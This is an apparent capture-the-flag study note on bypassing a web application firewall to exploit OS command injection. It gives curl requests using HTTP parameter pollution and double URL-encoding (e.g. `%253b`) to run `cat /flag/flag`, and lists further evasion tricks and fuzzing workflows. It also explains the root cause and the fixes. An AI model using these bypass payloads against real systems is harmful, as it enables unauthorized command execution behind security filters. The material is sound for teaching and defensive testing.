# WAF evasion — encodings & HTTP Parameter Pollution

**Signs**: a naive payload (`ls; cat /flag/flag`) gets `403 WAF: request blocked`, but a clean
command works. Hint "two readers, one request" — the WAF and the app parse the request differently.

## 1. Confirm the WAF
```bash
curl -s -o /dev/null -w '%{http_code}\n' "$T/run?cmd=ls"            # 200
curl -s -o /dev/null -w '%{http_code}\n' "$T/run?cmd=ls%3b+id"      # 403 ⇒ WAF on metachars
```

## 2. HTTP Parameter Pollution (WAF checks one copy, app uses another)
```bash
curl -s "$T/run?cmd=ls&cmd=ls%3b+cat+/flag/flag"       # WAF: first, app: last
curl -s "$T/run?cmd=ls%3b+cat+/flag/flag&cmd=ls"       # the opposite
curl -s "$T/run?cmd=ls" --data 'cmd=ls;id'             # query vs body
```
Framework behaviour: Flask `request.args.get` → first, `getlist()[-1]` → last; PHP → last;
ASP.NET → joins with `,`; Express → array.

## 3. Double encoding (app decodes again after the WAF)
```bash
curl -s "$T/run?cmd=ls%253b+cat+/flag/flag"     # wire %253b → WAF sees %3b → app decodes to ;
```
`%25` = `%`. Triple: `%25253b`. Note: the separator still needs a command before it (`ls;`), a bare
`; cat` is a syntax error.

## 4. Other encodings / tricks
- Mixed case (`SeLeCt`), unicode (`%u003b`, fullwidth `；`), overlong UTF-8 (`%c0%bb`)
- Chunked transfer-encoding splitting the body; `Content-Type` switch (JSON vs form)
- Insert `$IFS`, quotes, `\` inside words; newline instead of `;`
- Put the payload in a header/cookie/JSON field the WAF doesn't inspect

Script: `python scripts/injection/waf_variants.py "$T/run" cmd 'ls;cat /flag/flag'` sends HPP and
encoding variants and prints status + flag hits.

Without the script: the curl lines in steps 2–3 **are** the attack (3–4 requests). To try many
encodings at once, use **Burp Intruder** on the `cmd` value with payloads `ls%3bid`,
`ls%253bid`, `ls%25253bid`, `ls%0aid`, … and "URL-encode these characters" **off**, then sort by
status (200 vs 403). **commix** (`--tamper=...`) covers the "other tricks" in step 4 but not
HPP/double encoding ([tools/commix.md](../tools/commix.md)).

Seen in: `inj14` (GateKeeper: HPP `?cmd=ls&cmd=ls%3b+cat+/flag/flag` or double-encoded `%253b`).

## Why it happens
A WAF/filter in front of the app inspects the request **differently from how the app parses it**:
it reads the first of two duplicate parameters while the app reads the last (HTTP parameter
pollution), or it decodes once while the app decodes twice (`%253b` → `%3b` → `;`). The payload
looks harmless to the WAF and dangerous to the app.
```python
# WAF checks request.args.getlist("cmd")[0];  app uses request.args.getlist("cmd")[-1]
# app also does: cmd = urllib.parse.unquote(request.args["cmd"])   (second decode)
```

## Fix
- Fix the injection in the app (no shell + allowlist); a WAF is an extra layer, not the fix.
- Reject duplicate parameters; decode exactly once; normalise before validating.

**Explain it (exam)**: "OS command injection (CWE-78) with a WAF bypass via HTTP parameter pollution /
double URL-encoding (CWE-174): the WAF validates the first `cmd` (or the once-decoded value) while the
app executes the last (or twice-decoded) one. Fix: secure the command execution itself."
